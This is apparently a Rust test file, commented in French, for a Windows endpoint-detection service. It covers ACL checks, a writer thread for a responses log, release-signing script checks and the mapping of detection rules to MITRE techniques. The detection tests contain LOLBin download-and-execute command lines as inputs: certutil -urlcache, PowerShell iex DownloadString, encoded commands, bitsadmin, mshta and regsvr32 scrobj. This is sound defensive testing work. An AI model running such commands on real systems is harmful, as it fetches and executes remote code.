    let sec = |aces: Vec<Ace>| Securite { proprietaire: "S-1-5-18".into(), protege: false, aces, ace_inconnue: false };
    // Droits : lecture seule pour Utilisateurs = fermé ; écriture pour Utilisateurs, Utilisateurs authentifiés, Tout le monde = ouvert
    assert!(!o(Some(&sec(vec![ace("S-1-5-32-545", 0x1200a9, true), ace("S-1-5-18", 0x1f01ff, true), ace("S-1-5-32-544", 0x1f01ff, true)]))));
    for sid in ["S-1-5-32-545", "S-1-5-11", "S-1-1-0", "S-1-5-4"] {
        assert!(o(Some(&sec(vec![ace(sid, 0x2, true)]))), "écriture pour {sid}");
        assert!(o(Some(&sec(vec![ace(sid, 0x1000_0000, true)]))), "GENERIC_ALL pour {sid}");
        assert!(!o(Some(&sec(vec![ace(sid, 0x2, false)]))), "refus : pas une ouverture");
    }
    assert!(o(Some(&sec(vec![ace("S-1-5-32-545", 0x40000, true)]))), "changer les droits = ouvert");
    assert!(o(None), "droits illisibles = ouvert");
    assert!(o(Some(&Securite { ace_inconnue: true, ..sec(vec![]) })), "entrée non reconnue = ouvert");
    assert!(!o(Some(&sec(vec![ace("S-1-3-0", 0x1000_0000, true)]))), "CREATOR OWNER ne compte pas");
    // Chemins contrôlés : le fichier, puis chaque dossier jusqu'à la racine exclue
    assert_eq!(chemins_a_controler(r"C:\Program Files (x86)\Editeur\bin\app.exe", r"C:\Program Files (x86)"),
               vec![r"C:\Program Files (x86)\Editeur\bin\app.exe".to_string(), r"C:\Program Files (x86)\Editeur\bin".into(), r"C:\Program Files (x86)\Editeur".into()]);
    assert_eq!(chemins_a_controler(r"C:\Program Files\app.exe", r"C:\Program Files\"), vec![r"C:\Program Files\app.exe".to_string()]);
    // Seuil : seulement fermé ET privilégié
    let d = [r"C:\Program Files".to_string()];
    let p = r"C:\Program Files\Editeur\app.exe";
    assert_eq!(g(p, true, &d, true, true), Suspension);
    assert_eq!(g(p, true, &d, false, true), SuspensionSansSeuil, "dossier ouvert en écriture");
    assert_eq!(g(p, true, &d, true, false), SuspensionSansSeuil, "compte de l'utilisateur");
    // Hôtes de scripts ajoutés : jamais de seuil
    for h in ["dotnet.exe", "DENO.EXE", "bun.exe", "lua.exe", "Rscript.exe", "julia.exe", "AutoHotkey64.exe", "AutoIt3.exe", "MSBuild.exe", "csi.exe"] {
        assert_eq!(g(&format!(r"C:\Program Files\X\{h}"), true, &d, true, true), SuspensionSansSeuil, "{h}");
    }
}

#[test]
fn s110_14_connu_seulement_garanti() {
    use crate::vol_donnees::leurre_connu_garanti as c;
    let d = dossiers_de_test();
    let oui = |_: &[&str]| true;
    let ferme = |_: &str| true;
    let ouvert = |_: &str| false;
    let p = r"C:\Program Files\Veeam\VeeamAgent.exe";
    let vrai = || true;
    let faux = || false;
    assert!(c(p, &d, &oui, &ferme, &vrai));
    assert!(!c(p, &d, &oui, &ouvert, &vrai), "dossier ouvert en écriture : jamais connu");
    assert!(!c(p, &d, &oui, &ferme, &faux), "compte de l'utilisateur : jamais connu");
    let lus = std::cell::Cell::new(0);
    let compte = |_: &str| { lus.set(lus.get() + 1); true };
    let jetons = std::cell::Cell::new(0);
    let jeton = || { jetons.set(jetons.get() + 1); true };
    assert!(!c(r"C:\Users\x\AppData\Local\Temp\veeamagent.exe", &d, &oui, &compte, &jeton));
    assert_eq!(lus.get(), 0, "droits non lus hors d'un candidat");
    assert_eq!(jetons.get(), 0, "jeton non lu hors d'un candidat (S228-03)");
    let v = include_str!("vol_donnees.rs");
    assert!(v.contains("let connu = leurre_autorise(pid, &programme);"));
    assert!(v.contains("crate::politique::genre_suspension_garanti(programme, signe, &dossiers, ferme, privilegie)"));
}

#[test]
fn s228_01_liste_d_acceptation_des_droits() {
    // Audit de #228, S228-01 : écriture ou propriété hors de SYSTEM, Administrateurs, TrustedInstaller et des comptes de
    // service = ouvert
    use crate::natif::{Ace, Securite};
    use crate::politique::ouvert_en_ecriture as o;
    let ti = "S-1-5-80-956008885-3418522649-1831038044-1853292631-2271478464";
    let ace = |sid: &str, masque: u32| Ace { autorise: true, masque, sid: sid.into(), heritage_seul: false };
    let sec = |prop: &str, aces: Vec<Ace>| Securite { proprietaire: prop.into(), protege: false, aces, ace_inconnue: false };
    let defaut = vec![ace("S-1-5-18", 0x1f01ff), ace("S-1-5-32-544", 0x1f01ff), ace(ti, 0x1f01ff), ace("S-1-5-32-545", 0x1200a9), ace("S-1-3-0", 0x1000_0000), ace("S-1-15-2-1", 0x1200a9)];
    assert!(!o(Some(&sec(ti, defaut.clone()))), "Program Files par défaut : fermé");
    assert!(!o(Some(&sec("S-1-5-80-123-456", defaut.clone()))), "propriétaire compte de service");
    for sid in ["S-1-5-21-1-2-3-1001", "S-1-2-0", "S-1-2-1", "S-1-15-2-1", "S-1-5-19", "S-1-5-80-", "S-1-5-80-0"] {
        let mut a = defaut.clone();
        a.push(ace(sid, 0x2));
        assert!(o(Some(&sec(ti, a))), "écriture pour {sid}");
    }
    assert!(o(Some(&sec("S-1-5-21-1-2-3-1001", defaut.clone()))), "propriétaire utilisateur");
    assert!(o(Some(&sec("", defaut.clone()))), "propriétaire illisible");
}

#[test]
fn reponses_json_illisible_jamais_ecrase_et_ecriture_hors_verrou() {
    // Tri de l'inventaire de la phase 6 (2026-11-21) : S110-13 (fichier présent mais illisible jamais écrasé), S110-04 et
    // S110-16 (lecture et écritures hors du verrou ETAT)
    use crate::politique::{copie_a_ecrire, lecture_test as l, Lecture};
    assert_eq!(l(Lecture::Absent), (false, false, true), "absent : garde vide, fichier écrit");
    assert_eq!(l(Lecture::Refusee), (false, true, false), "lecture refusée : réponse gardée, fichier jamais écrasé");
    assert_eq!(l(Lecture::Texte("{")), (true, false, false), "contenu mal formé : réponse coupée, fichier gardé");
    assert_eq!(l(Lecture::Texte("{}")), (false, false, true));
    assert!(copie_a_ecrire(2, 1) && !copie_a_ecrire(1, 2) && !copie_a_ecrire(3, 3), "jamais une copie plus ancienne");
    let src = include_str!("politique.rs");
    let a = src.find("fn avec_copie<R>(").unwrap();
    let corps = &src[a..a + src[a..].find("\n}\n").or_else(|| src[a..].find("\r\n}\r\n")).unwrap()];
    assert!(corps.contains("drop(g);\n        let (texte, refusee) = lecture_initiale();") || corps.contains("drop(g);\r\n        let (texte, refusee) = lecture_initiale();"), "lecture initiale hors du verrou");
    let rendu = corps.rfind("drop(g);").expect("verrou rendu");
    let depot = corps.find("ecrire_copie(copie);").expect("copie déposée");
    assert!(rendu < depot, "copie déposée après avoir rendu le verrou");
    assert!(!corps.contains("commun::ecrire("), "aucune écriture sous ETAT");
}


#[test]
fn reponses_json_ecrivain_dedie() {
    // Audit de #230 : S230-01, le fil qui note une action ne fait que déposer la copie (aucune écriture sur le disque
    // dans ecrire_copie) ; S230-02, une écriture en échec est remise en attente et réessayée
    let src = include_str!("politique.rs");
    let d = src.find("fn ecrire_copie(").unwrap();
    let f = src[d..].find("fn ecrivain()").unwrap();
    let depot = &src[d..d + f];
    assert!(!depot.contains("commun::ecrire("), "le fil appelant n'écrit pas sur le disque");
    assert!(depot.contains("SIGNAL.notify_one();"));
    let e = &src[d + f..];
    assert!(e.contains("ecrire_registre(&h) };") && e.contains("let ecrite = resultat.is_ok();"));
    assert!(src.replace("\r\n", "\n").contains("fn ecrire_registre(h: &Historique) -> Result<(), String> {\n    commun::ecrire(FICHIER, h)"));
    assert!(e.contains("if g.is_none() {\n                    *g = Some((n, h));") || e.contains("if g.is_none() {\r\n                    *g = Some((n, h));"), "échec : copie remise en attente si aucune plus récente");
    assert!(e.contains("std::thread::sleep(std::time::Duration::from_secs(5));"), "nouvel essai 5 s plus tard");
}

#[test]
fn reponses_json_depot_garde_la_plus_recente() {
    // Prérelecture de #230, D1 : copies 5 et 6 déposées dans l'ordre inverse, la 6 reste en attente
    use crate::politique::deposer;
    let mut a: Option<(u64, &str)> = None;
    deposer(&mut a, (6, "six"));
    deposer(&mut a, (5, "cinq"));
    assert_eq!(a, Some((6, "six")), "une copie plus ancienne ne remplace jamais la plus récente en attente");
    deposer(&mut a, (6, "six bis"));
    assert_eq!(a, Some((6, "six")), "même numéro : gardée");
    deposer(&mut a, (7, "sept"));
    assert_eq!(a, Some((7, "sept")));
    let src = include_str!("politique.rs");
    assert!(src.contains("deposer(&mut EN_ATTENTE.lock().unwrap_or_else(|e| e.into_inner()), c);"), "ecrire_copie passe par deposer");
}

#[test]
fn reponses_json_commandes_attendent_leur_ecriture() {
    // Régression vue par la CI de #230 : une commande d'administrateur (ouvrir, clore, décision humaine) attend que sa
    // copie soit écrite ; le cycle (noter) et le fil des leurres (noter_suspension) n'attendent jamais
    let src = include_str!("politique.rs").replace("\r\n", "\n");
    for f in ["pub fn ouvrir(sorte: Sorte,", "pub fn clore(sortes: &[Sorte],", "pub fn decision_humaine(cible: &str, empreinte: Option<String>) {"] {
        let d = src.find(f).unwrap_or_else(|| panic!("{f}"));
        assert!(src[d..d + 200].contains("avec_attente(|e| {"), "{f} attend son écriture");
    }
    for f in ["pub fn noter(genre: Genre,", "pub fn noter_suspension(", "pub fn passer("] {
        let d = src.find(f).unwrap_or_else(|| panic!("{f}"));
        assert!(!src[d..d + 400].contains("avec_attente("), "{f} n'attend jamais le disque");
    }
    let ecr = &src[src.find("fn ecrivain()").unwrap()..];
    assert!(ecr.contains("*derniere = n;") && ecr.contains("ECRIT.notify_all();"), "le fil d'écriture signale chaque copie écrite");
    assert!(src.contains("attendre_ecriture(n, std::time::Duration::from_secs(10));"), "attente bornée");
}

#[test]
fn point2_commande_attend_sa_copie_hors_du_verrou_du_moniteur() {
    // Revue de l'auditeur du 2026-11-21, point 2 : une commande prend sa copie sous le verrou du moniteur, mais attend
    // l'écriture après l'avoir rendu. Mesure avec un disque ralenti (800 ms) : avant, le cycle attendait le disque
    // derrière la commande ; après, il prend le verrou aussitôt, et la commande attend toujours sa copie
    use crate::politique::{attendre_copies_commande, decision_humaine, regler_delai_ecriture_test};
    use std::sync::{Arc, Mutex};
    use std::time::{Duration, Instant};
    regler_delai_ecriture_test(800);
    let moniteur = Arc::new(Mutex::new(()));
    // Le « cycle » tente de prendre le verrou du moniteur 100 ms après le début de la commande
    let cycle = |m: Arc<Mutex<()>>| std::thread::spawn(move || {
        std::thread::sleep(Duration::from_millis(100));
        let t = Instant::now();
        let _g = m.lock().unwrap();
        t.elapsed()
    });
    // Avant : l'attente se faisait sous le verrou (ancien avec_attente)
    let c = cycle(moniteur.clone());
    {
        let _g = moniteur.lock().unwrap();
        decision_humaine("point2-avant", None);
        attendre_copies_commande();
    }
    let avant = c.join().unwrap();
    // Après : copie prise sous le verrou, attente après (canal.rs)
    let c = cycle(moniteur.clone());
    let debut = Instant::now();
    {
        let _g = moniteur.lock().unwrap();
        decision_humaine("point2-apres", None);
    }
    attendre_copies_commande();
    let commande = debut.elapsed();
    let apres = c.join().unwrap();
    regler_delai_ecriture_test(0);
    eprintln!("point 2, disque ralenti à 800 ms : le cycle attend le verrou {avant:?} avant, {apres:?} après ; la commande répond en {commande:?}");
    assert!(avant >= Duration::from_millis(500), "avant : le cycle attendait le disque ({avant:?})");
    assert!(apres < Duration::from_millis(300), "après : le cycle n'attend plus le disque ({apres:?})");
    assert!(commande >= Duration::from_millis(700), "la commande attend toujours sa copie ({commande:?})");
    let canal = include_str!("canal.rs").replace("\r\n", "\n");
    assert!(canal.contains("let r = moniteur.lock().unwrap().executer(c, partage, prealable);\n"), "verrou rendu à la fin de l'instruction");
    assert!(canal.contains("crate::politique::attendre_copies_commande();\n                r\n"), "une seule attente, après le verrou");
    let p = include_str!("politique.rs").replace("\r\n", "\n");
    let a = &p[p.find("fn avec_attente<R>").unwrap()..];
    let a = &a[..a.find("\n}\n").unwrap()];
    assert!(!a.contains("attendre_ecriture("), "plus d'attente sous le verrou du moniteur");
}


#[test]
fn s230_05_attente_bornee_et_jamais_dans_le_cycle() {
    // Audit de #230, S230-05 : une commande cesse d'attendre dès que sa copie est écrite ou que l'écriture a échoué ; les
    // levées faites par le cycle n'attendent jamais ; le fil d'écriture ne tient pas ECRITURE pendant l'écriture disque
    use crate::politique::attente_finie as f;
    assert!(f(5, 5, 0) && f(5, 6, 0), "écrite ou dépassée");
    assert!(f(5, 3, 5) && f(5, 3, u64::MAX), "échec signalé ou fil d'écriture absent");
    assert!(!f(5, 4, 4), "ni écrite ni échouée : on attend");
    let m = include_str!("moniteur.rs").replace("\r\n", "\n");
    assert!(m.contains("let r = self.debloquer(&t, &c, false);"), "levée du cycle sans attente");
    assert!(m.contains("let r = self.debloquer(t, cible, true);"), "levée par commande avec attente");
    assert!(m.contains("let clore = if commande { politique::clore } else { politique::clore_sans_attente };"));
    let p = include_str!("politique.rs").replace("\r\n", "\n");
    let e = p.find("fn ecrivain()").unwrap();
    let corps = &p[e..];
    assert!(corps.contains("let resultat = if deja { Ok(()) } else { ecrire_registre(&h) };"), "écriture disque hors du verrou ECRITURE");
    assert!(corps.contains("ECHOUEE.fetch_max(n, std::sync::atomic::Ordering::SeqCst);"), "échec signalé");
}

#[test]
fn s113_05_signataire_pris_dans_l_etat_de_la_verification() {
    // Tri de l'inventaire de la phase 6 (2026-11-21), S113-05 : la confirmation élevée ne relit plus le fichier par son
    // chemin après WinVerifyTrust (course par oplock, faux éditeur affiché) ; le sujet vient de l'état de la vérification
    let g = include_str!("../../src/Gui.cs");
    assert!(!g.contains("X509Certificate(chemin)"), "plus de relecture du fichier par son chemin");
    assert!(g.contains("Choix = 1, Fichier = p, Etat = 1 }"), "WTD_STATEACTION_VERIFY");
    assert!(g.contains("string sujet = SujetDeLEtat(donnees.Donnees);"));
    assert!(g.contains("donnees.Etat = 2;"), "état toujours fermé (WTD_STATEACTION_CLOSE)");
    assert!(g.contains("WTHelperGetProvSignerFromChain(donnees, 0, false, 0)") && g.contains("WTHelperGetProvCertFromChain(signataire, 0)"));
}

#[test]
fn signature_locale_script_unique_echec_ferme() {
    // Plan avant la première version signée, bloc 1.1 (décisions du mainteneur du 2026-11-21) : artefact « a-signer »
    // de la CI, empreinte comparée à celle de GitHub, MSI construit après la signature, manifeste d'après le MSI signé,
    // verifier-signatures.ps1, horodatage Certum puis DigiCert en repli, brouillon de version seulement
    let s = include_str!("../../signer-version.ps1").replace("\r\n", "\n");
    for verif in [
        r"if ($Tag -cnotmatch '^v\d+\.\d+(\.\d+)?$')",
        "if ($tete -ne $commitTag)",
        "if (git -C $racine status --porcelain)",
        "if (\"v$version\" -ne $Tag)",
        "n'est pas dans CLE_SIGNATURE",
        "$compiler.conclusion -ne 'success'",
        "$_.name -eq 'a-signer'",
        "if ($recue -ne $attendue)",
        "if ($s.Status -ne 'NotSigned')",
        "6AC824E1642D6F7277D0ED7EA09411A508F6116BA6FAE0AA5F2C7DAA2FF43D31",
        r"-Command '& $env:D4T_VERIFIER -Cles $env:D4T_CLES -Fichiers ($env:D4T_FICHIERS -split ''\|''); exit $LASTEXITCODE'",
        "if ($versionMsi -ne $attenduMsi)",
        "existe déjà sur GitHub",
    ] {
        assert!(s.contains(verif), "vérification absente : {verif}");
    }
    // Chaque vérification arrête le script ; un brouillon seulement, jamais une version publiée
    assert!(s.contains("function Arret([string]$t) { Write-Host \"ARRÊT : $t\" -ForegroundColor Red; exit 1 }"));
    assert!(s.contains("--draft --verify-tag") && !s.contains("gh release edit"), "brouillon, publié à la main");
    assert!(s.contains("foreach ($serveur in 'http://time.certum.pl/', 'http://timestamp.digicert.com')"), "Certum puis DigiCert");
    // Ordre : exécutables signés, puis MSI construit avec eux, puis MSI signé, puis manifeste, puis vérification
    let pos = |m: &str| s.find(m).unwrap_or_else(|| panic!("{m}"));
    assert!(pos("Signer @((Join-Path $bin 'deR4Tizer.exe')") < pos("construire-msi.ps1') -Version $version"));
    assert!(pos("construire-msi.ps1') -Version $version") < pos("Signer @((Join-Path $bin 'deR4Tizer.msi'))"));
    assert!(pos("Signer @((Join-Path $bin 'deR4Tizer.msi'))") < pos("Sha256 = (Sha256 (Join-Path $bin 'deR4Tizer.msi'))"));
    assert!(pos("Sha256 = (Sha256 (Join-Path $bin 'deR4Tizer.msi'))") < pos("-Command '& $env:D4T_VERIFIER"));
    assert!(pos("-Command '& $env:D4T_VERIFIER") < pos("gh release create $Tag"));
    // Prérelecture de #239 : verifier-signatures.ps1 jamais par -File (liste de fichiers coupée, D1) ; git par Natif
    // (exception de Windows PowerShell 5.1, D2) ; empreintes prises avant la vérification (S239-04) ; référence exacte
    // du tag (S239-05)
    assert!(!s.contains("-File (Join-Path $racine 'verifier-signatures.ps1')"));
    assert!(s.contains("Natif git -C $racine worktree add --detach $sources $commitTag"));
    assert!(pos("$empreintes = @{}") < pos("-Command '& $env:D4T_VERIFIER"));
    assert!(s.contains("repos/$Depot/git/ref/tags/$Tag"));
    // Audit de #239, S239-07 : CLE_SIGNATURE validée dès sa lecture ; aucune valeur insérée dans une ligne de commande
    assert!(s.contains(r"if ($cles -notmatch '^[0-9a-f]{64}(,[0-9a-f]{64})*$')"));
    assert!(pos(r"if ($cles -notmatch '^[0-9a-f]{64}") < pos("Signer @((Join-Path $bin 'deR4Tizer.exe')"));
    assert!(!s.contains("-Cles '$cles'") && !s.contains("-Command \"&"), "aucune ligne de commande construite avec des valeurs");
    // Audit de #239 : jeton seulement vers api.github.com (redirection suivie sans lui, S239-02) ; tag distant sur le
    // commit signé (S239-03) ; empreintes revérifiées avant l'envoi (S239-04) ; nettoyage (S239-01)
    assert!(s.contains("AllowAutoRedirect = $false") && s.contains("$sansJeton.GetByteArrayAsync($stockage)"));
    assert!(s.contains("if ($distant -ne $commitTag)"));
    assert!(pos("a changé depuis sa vérification") < pos("gh release create $Tag"));
    assert!(s.contains("Remove-Item -LiteralPath $Travail -Recurse -Force") && s.contains("worktree prune") && s.contains("$env:WIX = $wixAvant"));
    // Le nom du titulaire n'est jamais affiché ; le jeton de gh n'est jamais écrit
    for interdit in [".Subject", ".Issuer", "FriendlyName", "GetNameInfo", "Write-Host $jeton", "Write-Host \"$jeton"] {
        assert!(!s.contains(interdit), "{interdit}");
    }
    let wf = include_str!("../../.github/workflows/publication.yml");
    assert!(wf.contains("name: a-signer") && wf.contains("retention-days: 7"), "artefact à signer gardé 7 jours");
    // Revue de l'auditeur du 2026-11-22, point 3 : la valeur compilée est jointe à l'artefact, et la clé du certificat
    // lui est comparée (retrouvée dans le service) avant toute signature ; le test de comportement est
    // tests/test-cles-compilees.ps1, lancé par la CI
    assert!(wf.contains("bin/cles-compilees.txt") && wf.contains("\"$env:DER4TIZER_CLES_SIGNATURE\""));
    assert!(s.contains(". (Join-Path $racine 'cles-compilees.ps1')"));
    assert!(s.contains("'cles-compilees.txt,deR4Tizer.exe,deR4TizerSvc.exe'"));
    assert!(pos("if ($raisonCles) { Arret $raisonCles }") < pos("Signer @((Join-Path $bin 'deR4Tizer.exe')"));
    let cc = include_str!("../../cles-compilees.ps1");
    assert!(cc.contains("$texte.IndexOf($Brut") && cc.contains("-notmatch '[0-9A-Fa-f]'") && cc.contains("-notin $cles"));
    assert!(include_str!("../../.github/workflows/ci.yml").contains("./tests/test-cles-compilees.ps1"));
    assert!(!wf.contains("name: executables"));
    assert!(include_str!("../../docs/publication/signature-locale.md").contains("signer-version.ps1 -Tag vX.Y"));
}

#[test]
fn registre_reponses_echec_journalise_une_fois_et_publie() {
    // Revue de l'auditeur du 2026-11-21, point 1 : écriture de reponses.json en échec simulé, une ligne de journal au
    // premier échec et une au retour, rien entre les deux ; constat publié pendant l'échec, retiré au retour
    use crate::politique::{code_registre, Empechements, SuiviEcriture};
    let rien = Empechements::default();
    let mut s = SuiviEcriture::default();
    let premier = s.apres_essai(Some("accès refusé"), 1_000).expect("premier échec journalisé");
    assert!(premier.contains("reponses.json") && premier.contains("accès refusé"));
    assert!(s.apres_essai(Some("accès refusé"), 1_005).is_none(), "essai suivant en échec : rien au journal");
    assert!(s.apres_essai(Some("disque plein"), 1_010).is_none(), "autre raison, même série : rien au journal");
    assert_eq!(code_registre(&rien, s.echec_depuis), ("EcritureEnEchec", Some(1_000)), "constat levé pendant l'échec");
    let retour = s.apres_essai(None, 1_030).expect("retour journalisé");
    assert!(retour.contains("rétablie") && retour.contains("30 s"));
    assert!(s.apres_essai(None, 1_035).is_none(), "écriture normale : rien au journal");
    assert_eq!(code_registre(&rien, s.echec_depuis), ("", None), "constat retiré au retour");
    // Tous les cas où rien n'est écrit sont dits, jamais « écrit » (prérelecture de #236, D1) : lecture initiale refusée,
    // contenu mal formé, protection du dossier en échec, fil d'écriture absent
    let e = |f: fn(&mut Empechements)| { let mut x = Empechements::default(); f(&mut x); code_registre(&x, None).0 };
    assert_eq!(e(|x| x.lecture_refusee = true), "LectureRefusee");
    assert_eq!(e(|x| x.contenu_illisible = true), "ContenuIllisible");
    assert_eq!(e(|x| x.protection_en_echec = true), "ProtectionEnEchec");
    assert_eq!(e(|x| x.fil_absent = true), "EcritureEnEchec");
    // Copie dépassée : le suivi n'en tire rien (S236-01)
    assert!(include_str!("politique.rs").contains("let ligne = if deja { None } else {"));
    let i = include_str!("../../src/Incidents.cs");
    for code in ["\"LectureRefusee\"", "\"ContenuIllisible\"", "\"ProtectionEnEchec\"", "\"EcritureEnEchec\""] {
        assert!(i.contains(code), "page Santé : {code}");
    }
    let src = include_str!("politique.rs").replace("\r\n", "\n");
    let ecr = &src[src.find("fn ecrivain()").unwrap()..];
    assert!(ecr.contains(".apres_essai(") && ecr.contains("commun::journal(&m)"), "le fil d'écriture passe par le suivi");
    let m = include_str!("moniteur.rs");
    assert!(m.contains("politique::etat_registre()"), "état publié dans etat.json");
    let i = include_str!("../../src/Incidents.cs");
    assert!(i.contains("e.RegistreReponses") && i.contains("perdues au redémarrage"), "ligne de la page Santé");
}

/// Prérelecture de #255, D1 : deux chaînes aux mêmes processus mais aux signaux différents ont deux empreintes ; les
/// mêmes signaux, une seule ; le code ne contient jamais de technique
#[test]
fn audit_p2_chaine_code_des_signaux() {
    use crate::apprentissage::signature_avec;
    use crate::natif::InfoListe;
    let alerte_chaine = |code: &str, raison: &str| {
        let mut arbre = crate::chaines::Arbre::default();
        arbre.fixer_pid_service(crate::tests_detection::PID_SERVICE_ESSAI);
        let liste: std::collections::HashMap<u32, InfoListe> = [(100, ("explorer", 4)), (200, ("powershell", 100)), (300, ("cmd", 200))]
            .into_iter().map(|(pid, (nom, parent))| (pid, InfoListe { nom: nom.into(), parent })).collect();
        arbre.maj(&liste);
        arbre.signaler_code(200, 6, raison, &["T1059.001".to_string()], code);
        arbre.signaler_code(300, 6, "second signal", &[], "PRC-005");
        let mut a = arbre.alertes(&arbre.chaines());
        assert_eq!(a.len(), 1, "une chaîne");
        a.remove(0)
    };
    let a = alerte_chaine("PRC-002", "PowerShell obscurci");
    let b = alerte_chaine("PRC-003#PRC-003:certutil", "outil détourné");
    assert_eq!(a.regle, "CHA-001");
    assert!(!a.comportement.is_empty() && !a.comportement.contains("T1"), "code : {}", a.comportement);
    assert_eq!(a.comportement, "PRC-002+PRC-005");
    assert_ne!(signature_avec(&a, "e"), signature_avec(&b, "e"), "signaux différents, une seule empreinte");
    assert_eq!(signature_avec(&a, "e"), signature_avec(&alerte_chaine("PRC-002", "PowerShell obscurci"), "e"));
    // Code long ou non ASCII : empreinte courte, stable
    use crate::chaines::code_chaine;
    let long: Vec<(&str, &str)> = (0..20).map(|_| ("", "réseau : connexion très suspecte vers une adresse")).collect();
    let c = code_chaine(&long);
    assert!(c.starts_with("sha:") && c.len() == 20 && c == code_chaine(&long), "{c}");
    assert_eq!(code_chaine(&[("B", ""), ("A", ""), ("B", "")]), "A+B");
}

/// Audit de #255, S255-01 : deux règles ASR sur le même programme et le même fichier ont deux empreintes
#[test]
fn audit_p2_def007_regles_asr_distinctes() {
    use crate::apprentissage::signature_avec;
    let xml = |guid: &str| format!(r#"<Event><System><EventID>1121</EventID></System><EventData><Data Name='ID'>{guid}</Data><Data Name='Path'>C:\Users\Public\a.dll</Data><Data Name='Process Name'>C:\Users\Public\x.exe</Data></EventData></Event>"#);
    let a = crate::defender::traduire(&xml("D4F940AB-401B-4EFC-AADC-AD5F3C50688A")).expect("1121");
    let b = crate::defender::traduire(&xml("56A863A9-875E-4185-98A7-B882C64B5CE5")).expect("1121");
    assert_eq!(a.regle, "DEF-007");
    assert_eq!(a.comportement, "asr:d4f940ab-401b-4efc-aadc-ad5f3c50688a");
    assert_ne!(signature_avec(&a, "e"), signature_avec(&b, "e"));
}

// ------------------------------------------------- revue de l'auditeur du 2026-11-22, point 1 : techniques observées

fn info_processus_test(image: &str, ligne: &str) -> crate::processus::InfoProcessus {
    crate::processus::InfoProcessus::pour_test(image, Some(ligne), None)
}

/// PRC-003 sur certutil : la technique de certutil (T1105), jamais T1047 ni les autres outils de la règle
#[test]
fn audit_p1_prc003_certutil_sans_t1047() {
    let p = info_processus_test(r"C:\Windows\System32\certutil.exe", "certutil.exe -urlcache -split -f http://203.0.113.5/a.exe a.exe");
    let mut a = crate::processus::alerte_processus(1234, &p).expect("PRC-003");
    assert_eq!(a.regle, "PRC-003");
    crate::mitre::enrichir(&mut a);
    assert_eq!(crate::mitre::identifiants(&a), ["T1105"], "certutil : T1105 seulement ({})", a.mitre);
    assert!(!a.mitre.contains("T1047") && !a.mitre.contains("T1197") && !a.mitre.contains("T1218"));
    // L'outil vient du motif qui a correspondu, pas d'un nom vu ailleurs dans la ligne
    let w = info_processus_test(r"C:\Windows\System32\wbem\wmic.exe", r"wmic process call create C:\certutil\x.exe");
    let mut b = crate::processus::alerte_processus(1, &w).expect("PRC-003 wmic");
    crate::mitre::enrichir(&mut b);
    assert_eq!(crate::mitre::identifiants(&b), ["T1047"]);
    for (ligne, t) in [("bitsadmin /transfer j http://x/y c:\\y", "T1197"), ("mshta http://x/y.hta", "T1218"),
                       ("regsvr32 /s /n /u /i:http://x/y.sct scrobj.dll", "T1218"), ("rundll32 javascript:\"\\..\\mshtml\"", "T1218")] {
        assert_eq!(crate::processus::technique_prc003(ligne), t, "{ligne}");
    }
    // Prérelecture de #258, réserve 1 : deux outils vus, les deux techniques
    let deux = info_processus_test(r"C:\Windows\System32\cmd.exe", r"cmd /c certutil -urlcache -f http://x/a.exe a.exe & wmic process call create a.exe");
    let mut c = crate::processus::alerte_processus(2, &deux).expect("PRC-003");
    crate::mitre::enrichir(&mut c);
    assert_eq!(crate::mitre::identifiants(&c), ["T1105", "T1047"]);
}

/// Revue externe du 2026-11-22, point mineur : PRC-002 sur un téléchargement seul ne porte plus T1027 Code obscurci ;
/// l'obscurcissement la porte, une ligne qui a les deux porte les deux ; le code de comportement nomme les motifs vus
#[test]
fn revue_prc002_obscurci_seulement_si_vu() {
    use crate::processus::{alerte_processus, codes_prc002, technique_prc002};
    let ps = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";
    let tele = "powershell -c iex (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a')";
    let mut a = alerte_processus(1, &info_processus_test(ps, tele)).expect("PRC-002");
    assert_eq!(a.regle, "PRC-002");
    assert_eq!(a.comportement, "PRC-002:telecharge");
    crate::mitre::enrichir(&mut a);
    assert_eq!(crate::mitre::identifiants(&a), ["T1059.001"], "téléchargement seul ({})", a.mitre);
    assert!(!a.mitre.contains("T1027"));
    let enc = format!("powershell -NoProfile -EncodedCommand {}", "A".repeat(48));
    let mut b = alerte_processus(2, &info_processus_test(ps, &enc)).expect("PRC-002 encodé");
    assert_eq!(b.comportement, "PRC-002:obscurci");
    crate::mitre::enrichir(&mut b);
    assert_eq!(crate::mitre::identifiants(&b), ["T1059.001", "T1027"]);
    let deux = "powershell iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String((New-Object Net.WebClient).DownloadString('http://x/a'))))";
    assert_eq!(technique_prc002(deux), "T1059.001 / T1027");
    assert_eq!(codes_prc002(deux), ["obscurci", "telecharge"]);
    for (ligne, t) in [("pwsh -c [Convert]::FromBase64String($x)", "T1059.001 / T1027"), ("powershell -c (New-Object Net.WebClient).DownloadFile('http://x/a','a')", "T1059.001"),
                       ("powershell -w hidden -c iex $s", "T1059.001"), ("powershell -c Invoke-Expression $s", "T1059.001")] {
        assert_eq!(technique_prc002(ligne), t, "{ligne}");
    }
    // Le motif de la règle reste la réunion des motifs : mêmes lignes vues qu'avant le découpage
    for ligne in [tele, enc.as_str(), deux, "powershell -File a.ps1", "powershell -enc YQ==", "cmd /c downloadstring", "pwsh -windowstyle hidden -c start http://x"] {
        let regle = crate::processus::suspicions_regles(ligne).iter().any(|(_, id)| *id == "PRC-002");
        assert_eq!(regle, !codes_prc002(ligne).is_empty(), "{ligne}");
    }
    assert!(matches!(crate::regles::techniques("PRC-002"), Some(crate::regles::Techniques::ParLAlerte)));
}

/// PER-001 sur une clé Run : T1547.001, jamais T1546.003 ni les autres types de la règle
#[test]
fn audit_p1_per001_cle_run_sans_t1546() {
    let e = crate::commun::EntreeDemarrage {
        cle: "Run (machine)|x".into(), categorie: "Run (machine)".into(), nom: "x".into(),
        commande: r"C:\Users\Public\x.exe".into(), cible: r"C:\Users\Public\x.exe".into(), ..Default::default()
    };
    let mut a = crate::persistance::alerter(&e, "NOUVEAU");
    assert_eq!(a.regle, "PER-001");
    crate::mitre::enrichir(&mut a);
    assert_eq!(crate::mitre::identifiants(&a), ["T1547.001"], "clé Run ({})", a.mitre);
    assert!(!a.mitre.contains("T1546") && !a.mitre.contains("T1543") && !a.mitre.contains("T1053"));
    // PER-002 sur la même clé : T1547.001 seulement (plus T1112)
    let mut m = crate::persistance::alerter(&e, "MODIFIÉ");
    assert_eq!(m.regle, "PER-002");
    crate::mitre::enrichir(&mut m);
    assert_eq!(crate::mitre::identifiants(&m), ["T1547.001"]);
    use crate::persistance::technique_entree;
